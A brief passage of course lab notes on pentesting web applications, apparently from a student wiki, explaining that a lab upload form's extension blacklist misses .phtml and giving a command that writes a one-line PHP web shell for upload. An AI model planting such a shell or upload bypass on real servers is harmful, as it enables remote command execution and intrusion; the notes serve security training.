## [Main Doc](https://github.com/sophialevasseur/SEC-335/wiki/Week-11-%E2%80%90-Pentesting-Web-Applications)

* On this lab, .phtml is not on the blacklist and the web server executes it (a "legacy compatibility" configuration). And because this form checks only the filename, no Burp trick is needed; the browser uploads it happily as-is:

### 1. Create a new webshell: shell.phtml:
```
echo '<?php system($_GET["cmd"]); ?>' > ~/Desktop/NewShell.phtml
```

